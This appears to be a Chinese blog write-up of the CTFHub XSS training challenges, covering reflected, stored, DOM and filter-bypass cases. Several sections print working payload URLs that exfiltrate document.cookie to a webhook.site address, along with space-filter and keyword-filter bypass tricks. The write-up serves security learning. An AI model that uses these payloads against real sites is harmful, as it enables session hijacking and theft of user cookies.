---
title: CTFHub XSS 技能树
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - 靶场
description: web 靶场
abbrlink: 7d6781ec
date: 2026-12-27 20:22:00
---

<!-- more -->

## 1. 反射型

- 在页面输入信息后查看源码，发现输入直接进入了 `<h1></h1>` 之间，推测此处存在 XSS
- 另一个输入框的作用是模拟用户点击我们构造好的 URL
- 在 `name` 处输入 `<script>alert(1)</script>` 触发弹窗，证实存在 XSS
- 构造 payload 获取 bot 的 cookie 并外带至 webhook 取得 flag
- 注意：在输入框直接输入 payload 需要 URL 编码，否则加号会被识别为空格，导致 JS 语法错误

![反射型拿到 flag](01-reflected.png)

## 2. 存储型

- 看起来跟反射型没有什么区别，抓包后发现传递的数据是以 POST 表单的形式被存储起来的，对应现实中不加过滤保存的评论
- 所以要以 POST 方法实行 XSS：先把 payload 进行 URL 编码后提交保存

![POST 提交保存](02-stored-post.png)

- 再让 bot 直接访问本网页即可

![bot 访问后拿到 flag](03-stored-bot.png)

## 3. DOM 反射

- 查看前端源码，发现输入位于 `<script>` 之间的 `innerHTML` 处理中，并且被拼接到上面的 `<p>` 标签之间
- 由于安全措施，`innerHTML` 不会把处理数据中的 `<script>` 当作 JS 代码执行
- 所以有两种方法：事件属性触发，或引号闭合逃逸
- 引号闭合逃逸 `';alert(1);//`：逃逸出来的 `alert(1)` 直接在 script 中；事件属性则是一种“延时触发”的思路

![DOM 反射源码](04-dom-reflect-code.png)

- 引号闭合 payload：

```text
http://challenge-77c353732566e7bd.sandbox.ctfhub.com:10800/?text='%3Bnew%20Image().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%3B%2F%2F
```

- 取得 flag

![取得 flag](05-dom-reflect-flag.png)

- 事件属性触发：

```js
$("#text")[0].innerHTML = '<img src=x onerror="new Image().src=`https://webhook.site/64767edb-a285-46aa-9c9b-08368d4d877c/?c=`+document.cookie">';
```

## 4. DOM 跳转

- 前端源码：不安全的直接拼接跳转，可以使用 `javascript:` 伪协议
- 逻辑：先取查询字符串，按 `=` 切割为数组，再按下标从 1 开始拼接（去掉开头 `?`），判断参数名是否为 `jumpto`，是则拼接跳转

![DOM 跳转源码](06-dom-jump-code.png)

- 禁用 POST 方法，不能在页面输入框直接提交

![禁用 POST](07-dom-jump-get-disabled.png)

- 切片数组的动作使输入受到限制，但前端的切片发生在 URL 解码之前，所以只需要编码即可
- payload：

```text
http://challenge-07e9e05ab7510f6a.sandbox.ctfhub.com:10800/?jumpto=javascript:new%20Image().src%3D'https://webhook.site/64767edb-a285-46aa-9c9b-08368d4d877c/?c%3D'%2Bdocument.cookie;void%200
```

- 注意处理顺序：`location.href` 在处理数据时要匹配 `javascript` 后面的冒号，冒号不能编码，编码后前端就认不出来了
- 尝试直接 `?jumpto=javascript:alert(document.cookie)` 获取 flag，但弹窗在本地浏览器上也看不到

## 5. 过滤空格

- 后端过滤了空格
- 内联注释、Tab（`%09`）、换行（`%0A`）、回车（`%0D`）绕过，只有内联注释成功
- HTML 标签上下文中可以用 `/` 代替空格；HTML 实体编码 `&#x20;` 也会被解码为空格
- 内联注释 payload：

```text
http://challenge-33d0e672ccd7ad79.sandbox.ctfhub.com:10800/?name=%3Cscript%3Enew%2F**%2FImage().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%3C%2Fscript%3E
```

- 加号还可以用 `.concat()` 语法替代

![内联注释](08-space-inline-comment.png)

- `/` 代替空格存在限制，还是需要结合内联注释使用

```text
http://challenge-33d0e672ccd7ad79.sandbox.ctfhub.com:10800/?name=%3Cimg%2Fsrc%3D%22null%22%2Fonerror%3D%22new%2F%2A%2A%2FImage%28%29.src%3D%27https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D%27%2Bdocument.cookie%22%3E
```

![斜杠绕过](09-space-slash.png)

- Tab、换行、回车全部失效
- HTML 实体编码成功，但只能在属性值里的空格中使用，作用不大

## 6. 过滤关键词

- `script` 会被替换为空格，尝试双写绕过，成功
- 尝试事件属性，`img` 被删，双写绕过
- 尝试 `svg`，没有被拦截
- 用 svg 构造 payload：

```text
http://challenge-55d9e0bc2d8a6927.sandbox.ctfhub.com:10800/?name=%3Csvg%20onload%3D%22new%20Image().src%3D'https%3A%2F%2Fwebhook.site%2F64767edb-a285-46aa-9c9b-08368d4d877c%2F%3Fc%3D'%2Bdocument.cookie%22%3E
```

![svg 拿到 flag](10-keyword-svg.png)
